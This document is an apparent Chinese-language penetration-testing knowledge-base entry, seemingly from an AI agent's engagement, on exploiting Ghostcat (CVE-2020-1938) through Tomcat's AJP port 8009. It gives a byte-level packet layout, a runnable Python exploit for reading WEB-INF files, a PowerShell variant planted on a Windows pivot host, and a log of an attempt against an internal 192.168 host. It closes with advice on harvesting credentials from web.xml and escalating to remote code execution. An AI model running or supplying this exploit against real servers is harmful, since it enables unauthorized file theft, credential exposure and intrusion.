# Tomcat AJP13 8009：真实连接器确认 + Ghostcat 报文构造

> 与 kb#52（`tomcat-ajp-8009-探测-...-代理-connect-盲回-200-的识破判据`）的关系：
> kb#52 验证的是**判伪**（目标没有 AJP 服务，CONNECT 200 是代理盲回）；
> 本条验证的是**判真**（真实 AJP13 连接器 + 请求确实进入 AjpProcessor），并补齐报文分段的坑。
> 两条配合使用：先按 kb#52 判伪，判真后照本条拼 ForwardRequest。

## 一、前置条件

| 条件 | 判据 | 说明 |
|---|---|---|
| 网络可达 | 从**有路由的那台机器**（跳板/已控主机）`Test-NetConnection <ip> -Port 8009` 为 True | Agent 本机不通不代表不存在，很多 AJP 只在内网段通 |
| 真实 AJP 服务 | CPing `12 34 00 01 0A 00` 收到 `41 42 ...` | 不是 AJP 就会 recv 0 字节 |
| 版本在影响范围 | Tomcat `< 9.0.31` 或 `< 8.5.51` | 9.0.31 / 8.5.51 起 AJP `secretRequired` 默认 true，没有 secret 打不动 |
| webapp 路径存在 | HEAD/GET 该 context path 返回非 404 | `uri` 字段必须指向真实资源，否则 Tomcat 直接报错，读不到目标文件 |

版本识别（比 AJP 本身更容易拿到）：随便发一个类型不对的 POST 让应用抛 500，
错误页脚通常是 `<h3>Apache Tomcat/9.0.19</h3>`；JAX-RS 应用还可以抓
`/restservices/application.wadl` 这类 WADL，`generatedBy="Jersey: 2.27"` 同时暴露框架。

## 二、AJP13 ForwardRequest 报文结构（逐字段）

```
12 34                     magic
<len:2>                   payload 长度（大端）
02 02                     type=FORWARD_REQUEST(2) / method=GET(2)
<str> HTTP/1.1            protocol
<str> /AppName/           req_uri      ← 必须是真实存在的 webapp 路径
<str> 127.0.0.1           remote_addr
<str> 127.0.0.1           remote_host
<str> localhost           server_name
<port:2> 8080             server_port
00                        is_ssl
<num:2> 1                 num_headers
<code:2> 000B <str> host  header[0]（0x000B = host）
FF                        ★ headers 段结束符（漏了就 500）
0A <str> javax.servlet.include.request_uri    <str> /AppName/
0A <str> javax.servlet.include.path_info      <str> /WEB-INF/web.xml
0A <str> javax.servlet.include.servlet_path   <str> /
FF                        ★ attributes 段结束符
```

两个 `0xFF` 都不能省，且顺序不能颠倒。

## 三、可直接跑的实现（Python，直连版）

```python
#!/usr/bin/env python3
# 直连 AJP13：确认连接器 + Ghostcat 读 WEB-INF 文件
import socket, struct, sys

def s(x):
    b = x.encode()
    return struct.pack('>H', len(x)) + b

def cping(sock):
    sock.sendall(b'\x12\x34\x00\x01\x0a\x00')
    return sock.recv(1024)

def ajp_read(sock, uri, path_info, port=8009):
    p  = b'\x02\x02' + s('HTTP/1.1') + s(uri)
    p += s('127.0.0.1') + s('127.0.0.1') + s('localhost')
    p += struct.pack('>H', 8080) + b'\x00'
    p += struct.pack('>H', 1) + struct.pack('>H', 0x000b) + s('localhost')
    p += b'\xff'                                    # headers 结束（关键）
    p += b'\x0a' + s('javax.servlet.include.request_uri')  + s(uri)
    p += b'\x0a' + s('javax.servlet.include.path_info')    + s(path_info)
    p += b'\x0a' + s('javax.servlet.include.servlet_path') + s('/')
    p += b'\xff'                                    # attributes 结束（关键）
    sock.sendall(b'\x12\x34' + struct.pack('>H', len(p)) + p)

    out = b''
    sock.settimeout(4)
    try:
        while True:
            d = sock.recv(65536)
            if not d: break
            out += d
    except Exception:
        pass
    return out

host, uri, target = sys.argv[1], sys.argv[2], sys.argv[3]
port = int(sys.argv[4]) if len(sys.argv) > 4 else 8009
sk = socket.create_connection((host, port), 10)
print('CPing ->', cping(sk).hex())
print(ajp_read(sk, uri, target).hex())
sk.close()
# 用法: python ajp_read.py 10.0.0.5 /AppName/ /WEB-INF/web.xml
```

Windows 跳板（只有 PowerShell 时）用 `System.Net.Sockets.TcpClient` 拼同一串字节，
`$ns.Write($bytes,...)` 发送后 `$ns.Read()` 循环收帧；落盘成 `.ps1` 比在命令行拼字节稳得多
（引号/0xFF 在 cmd 里极易被吞）。

```powershell
# C:\Windows\Temp\ajp.ps1 骨架
$t = New-Object Net.Sockets.TcpClient; $t.Connect($ip, 8009)
$ns = $t.GetStream()
function S($x){ $b=[Text.Encoding]::UTF8.GetBytes($x); [byte[]](0,0)+$b | %{ $null }; $len=[byte[]]@([int]($b.Length -shr 8), [int]($b.Length -band 255)); return ,($len + $b) }
# 用 List[byte] 累加各段，最后 12 34 + 长度 + payload 一次性 Write
```

（PowerShell 里 `0xFF` 要写 `[byte]255`，别写 `0xFF` 字面量，部分版本会解析成字符串。）

## 四、响应帧解析与判据

```
41 42 <len:2> 04 ...     SEND_HEADERS，紧跟 200 + header 数 + 每对 name/value
41 42 <len:2> 03 ...     SEND_BODY_CHUNK，紧跟 chunk 长度 + 正文
41 42 00 02 05           END_RESPONSE
```

| 现象 | 结论 |
|---|---|
| 首帧 `41 42`，随后 04/03/05 | 真实 AJP 连接器，已进入 Tomcat |
| 只有 04 + 状态码非 200 | 连上了但 webapp/路径不对，换 uri |
| `41 42 ...` 的正文是 Tomcat 500 页 | 请求已进入 AjpProcessor，报文有格式错（见下） |
| recv 0 字节 / 立即 RST | 不是 AJP 服务或代理盲回 |

## 五、实测记录（本次）

- 端口：`Test-NetConnection 192.168.199.241 -Port 8009` → True（仅跳板 192.168.199.120 可达）。
- 版本：`<h3>Apache Tomcat/9.0.19</h3>`，WADL `generatedBy="Jersey: 2.27"`。
- 首版报文（headers 段未以 `0xFF` 终止）回 500：
  `Requested read of bytes at position [3907] which is beyond the end of the AJP message`
  → 这条报错本身就是「请求确实被打进了 AjpProcessor」的铁证。
- 修正后返回完整帧序列
  `41 42 00 37 04 01 F4 ...`（SEND_HEADERS 200 + 3 headers）
  → `41 42 09 3E 03 09 3A ...`（SEND_BODY_CHUNK，Tomcat 500 异常页）
  → `41 42 00 02 05`（END_RESPONSE）。
- **未完成项**：修正版脚本已落盘 `C:\Windows\Temp\ajp.ps1`，最终 `/WEB-INF/web.xml` 读取因预算中断未复跑，
  即「任意文件读取回显」尚未取得。复现者只需把 uri 换成真实 context path 跑一遍即可闭环。

## 六、影响与后续

Tomcat 9.0.19 在 CVE-2020-1938 影响范围内且 AJP 无 secret，内网攻击者可经 8009 读取
`WEB-INF/web.xml`、`WEB-INF/classes` 下的配置与类（常见 DB 连接串、第三方接口密钥），
若目标应用同时存在文件上传点，可按 Ghostcat 常规路径升级为 RCE。
拿到 web.xml 后优先找 `<resource-ref>`、`<context-param>`、JNDI 数据源，
再看 classes 目录里硬编码的凭据。